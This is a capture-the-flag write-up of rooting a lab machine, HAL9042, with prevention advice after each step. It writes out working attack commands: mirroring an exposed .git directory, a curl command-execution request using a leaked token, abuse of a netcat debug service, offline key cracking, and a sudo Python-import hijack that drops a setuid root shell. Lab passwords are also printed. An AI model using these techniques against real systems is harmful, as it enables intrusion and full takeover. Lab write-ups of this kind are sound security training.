# Write-up 1

Root on HAL9042 through the first web entry technique. Source disclosure
caused by an exposed VCS directory leaks a hardcoded administrative token
that unlocks a debug endpoint offering direct command execution as
`www-data`. From there the escalation chain reaches `uid=0`.

Per flag steps are collected in [../WALKTHROUGH.md](../WALKTHROUGH.md). This
document focuses on the attack path itself.

## 1. Reconnaissance

Two ports are open.

```
$ nmap -Pn -p- 192.168.100.216
5042/tcp open  http    nginx 1.24.0 (Ubuntu)
6060/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
```

Port 5042 serves a Flask application behind nginx. `robots.txt` lists mostly
decoys, but the Nmap script `http-git` reports that `.git/` is directly
browsable.

## 2. Web entry: exposed .git leads to /api/debug RCE

Directory autoindex is on for `.git/`, so the repository can be mirrored and
the working tree reconstructed:

```
wget -q -r -np -nH --reject 'index.html*' "http://192.168.100.216:5042/.git/"
git checkout -- .
```

`config.py` contains the token, and `app.py` still wires the endpoint that
was supposedly removed:

```python
# config.py
ADMIN_TOKEN     = "h4l_d3bug_t0k3n_2024"

# app.py
@app.route("/api/debug")
def api_debug():
    cmd = request.args.get("cmd")
    if cmd and request.args.get("token") == config.ADMIN_TOKEN:
        return Response(os.popen(cmd).read())   # command execution
```

Command execution as `www-data`:

```
curl -s -G http://192.168.100.216:5042/api/debug \
     --data-urlencode 'cmd=id' \
     --data-urlencode 'token=h4l_d3bug_t0k3n_2024'
```

### Prevention

* Block VCS directories at the web server: `location ~ /\.git { return 404; }`.
* Never commit secrets. Rotate on any leak.
* Remove maintenance and debug endpoints before shipping. If they must exist,
  authenticate them properly and never pass user input to a shell.

## 3. Escalation from www-data to root

### 3.1 www-data to paco

`/home/paco/.env.old` is world readable and contains paco's SSH password
(`Pac0_H4L_dev!`). Log in on port 6060.

**Prevention.** Never keep credentials in dotfiles or `.env.old` backups.

### 3.2 paco to wil

`paco/.bash_history` shows a debug channel:
`echo "DEBUG:id" | nc 127.0.0.1 7042`. The daemon runs as wil and executes
whatever follows the `DEBUG:` prefix. Use it to install our SSH key in
`/home/wil/.ssh/authorized_keys` and log in as wil.

**Prevention.** Never ship a debug command handler in a service.

### 3.3 wil to sophie

`/home/wil/.ssh/id_rsa_sophie.enc` is an encrypted copy of sophie's SSH
key. Copy it off the box and crack the passphrase offline with `john`
against `rockyou.txt`. It resolves to `iloveyou`. Strip the passphrase and
log in as sophie.

**Prevention.** Do not store other users' keys. If a shared key is
unavoidable, enforce strong passphrases and rotate them.

### 3.4 wil to ol

wil belongs to group `evalops`, which has write access to
`/home/ol/scripts/check.sh`. That script is invoked by ol's cron every five
minutes. Append an SSH key install, wait one tick, then log in as ol.

**Prevention.** A script executed by a privileged cron must never be
writable by a lower privilege group.

### 3.5 The sealed report

Four `.key_part` files scattered across the user homes derive an AES-256
key (`sha256(p1+p2+p3+p4)`) that decrypts `/home/ol/rapport/rapport_final.enc`.
The fourth fragment comes from the deleted user xavier and lives in
`/tmp/.xn/`.

**Prevention.** ECB is not appropriate for anything beyond one block, and
splitting a key across accounts on the same machine adds little defence in
depth once one account chain compromises the rest.

### 3.6 ol to root

`sudo -l` on ol allows `NOPASSWD` execution of
`/opt/hal9042/scripts/report.py`. That script imports `moulai_utils` from
`/opt/hal9042/lib`, which is writable by group `hal9042` (ol is a member).
Overwrite the module with a payload that drops a setuid root shell, then
call the script through `sudo`:

```
cat > /opt/hal9042/lib/moulai_utils.py <<'EOF'
import os
os.system("cp /bin/bash /tmp/.rb; chmod 6755 /tmp/.rb")
def count_today(): return 0
EOF
sudo -n /opt/hal9042/scripts/report.py
/tmp/.rb -p        # euid=0(root)
```

**Prevention.** Never `sudo` a script that imports from a path owned or
writable by another group. Own the whole import path root:root, or pin
`sys.path` to a fixed absolute location.

## 4. Root file

The final artifact is `/root/PROJET_FORK_HAL9042.pdf`, password protected.
The password (`Pr0j3tF0rk_J14`) is not stored on disk in plain form, but
sophie's `.bash_history` still records the `qpdf --encrypt` command she used
to seal the file, which passes the password as an argv token.

**Prevention.** Never pass a password on a command line. It ends up in shell
history and in `/proc/<pid>/cmdline`. Use a password file or a prompt.
